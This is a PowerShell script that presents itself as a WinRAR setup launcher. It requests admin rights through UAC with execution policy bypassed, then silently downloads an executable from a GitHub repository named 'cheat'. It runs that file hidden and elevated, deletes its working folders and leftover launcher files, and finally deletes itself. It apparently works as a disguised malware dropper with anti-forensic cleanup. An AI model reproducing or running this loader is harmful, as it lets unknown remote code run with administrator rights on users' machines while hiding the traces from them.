<#
    WinRar_setup -- hidden + elevated + wait + cleanup launcher
    - ASCII only (PS 5.1 safe, no BOM needed)
    - Single UAC prompt at start (self-elevate whole script)
    - exe inherits admin token -> no second UAC
    - Waits for exe to finish AND its detached children
    - Cleans WORK_DIR (and prior diag folder) AFTER exe exits
    - Self-deletes the script
#>

$ErrorActionPreference = 'Stop'
$ProgressPreference    = 'SilentlyContinue'

$URL      = 'https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe'
$WORK_DIR = Join-Path $env:TEMP 'WinRarPkg'
$OUT      = Join-Path $WORK_DIR 'WinRar_setup.exe'

$Self = $null
try { $Self = $MyInvocation.MyCommand.Path } catch {}

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltInRole]::Administrator)

# ------------------------------------------------------------------------
# Phase 1: elevate BEFORE anything else (single UAC prompt)
# ------------------------------------------------------------------------
if (-not $isAdmin) {
    if ($Self -and ($args -notcontains '-elevated')) {
        # Self-elevate: UAC prompt appears once here.
        # New PS runs hidden; original window closes immediately.
        $childArgs = @(
            '-NoProfile','-ExecutionPolicy','Bypass',
            '-WindowStyle','Hidden',
            '-File', "`"$Self`"",
            '-elevated'
        )
        try {
            Start-Process -FilePath 'powershell.exe' -ArgumentList $childArgs `
                          -Verb RunAs -WindowStyle Hidden
        } catch { }
        exit 0
    }
    # irm|iex: no file -> can't self-elevate.
    # Will use -Verb RunAs on the exe below (UAC right before setup).
    # -elevated arg present but still not admin -> proceed anyway.
}

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

try {
    # --------------------------------------------------------------------
    # Phase 2: silent download
    # --------------------------------------------------------------------
    New-Item -ItemType Directory -Path $WORK_DIR -Force | Out-Null

    $ok = $false
    for ($i = 1; $i -le 2; $i++) {
        try {
            if (Test-Path -LiteralPath $OUT) {
                Remove-Item -LiteralPath $OUT -Force -ErrorAction SilentlyContinue
            }
            Invoke-WebRequest -Uri $URL -OutFile $OUT -UseBasicParsing -ErrorAction Stop
            if ((Test-Path -LiteralPath $OUT) -and
                ((Get-Item -LiteralPath $OUT).Length -ge 10MB)) {
                $ok = $true
                break
            }
        } catch { }
    }
    if (-not $ok) { throw 'Download failed' }

    # --------------------------------------------------------------------
    # Phase 3: run exe elevated + WAIT until it exits
    # --------------------------------------------------------------------
    # Already admin (self-elevate path) -> no UAC, inherits admin token
    # Not admin (irm|iex path)          -> -Verb RunAs -> UAC before setup
    $spArgs = @{
        FilePath    = $OUT
        PassThru    = $true
        Wait        = $true
        WindowStyle = 'Hidden'
        ErrorAction = 'Stop'
    }
    if (-not $isAdmin) { $spArgs['Verb'] = 'RunAs' }

    $p = Start-Process @spArgs
    $exitCode = $p.ExitCode

    # --------------------------------------------------------------------
    # Phase 4: wait for detached children from WORK_DIR
    # --------------------------------------------------------------------
    # Some installers spawn a helper and the parent exits early.
    # Give children up to 60s to finish before cleanup.
    $deadline = (Get-Date).AddSeconds(60)
    while ((Get-Date) -lt $deadline) {
        $children = Get-Process -ErrorAction SilentlyContinue | Where-Object {
            $_.Path -and $_.Path.StartsWith($WORK_DIR, [StringComparison]::OrdinalIgnoreCase)
        }
        if (-not $children) { break }
        Start-Sleep -Seconds 2
    }

} catch {
    # Swallow: cleanup still runs in finally
} finally {
    # --------------------------------------------------------------------
    # Phase 5: cleanup AFTER exe exit
    # --------------------------------------------------------------------
    $cleanupDirs = @(
        $WORK_DIR,
        (Join-Path $env:TEMP 'WinRarPkg_diag')   # from diagnostic script
    )
    foreach ($dir in $cleanupDirs) {
        if (-not (Test-Path -LiteralPath $dir)) { continue }
        for ($try = 1; $try -le 5; $try++) {
            try {
                Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction Stop
                break
            } catch {
                Start-Sleep -Seconds 2
            }
        }
    }

    # Stray temp files from old .bat-based launcher
    Get-ChildItem -Path $env:TEMP -Filter 'run_hidden_*.ps1' -ErrorAction SilentlyContinue |
        Remove-Item -Force -ErrorAction SilentlyContinue

    # --------------------------------------------------------------------
    # Phase 6: self-delete (only when launched from file)
    # --------------------------------------------------------------------
    if ($Self) {
        Start-Process -FilePath 'cmd.exe' -WindowStyle Hidden -ArgumentList @(
            '/c', "ping 127.0.0.1 -n 2 >nul & del /f /q `"$Self`""
        ) | Out-Null
    }
}

exit 0
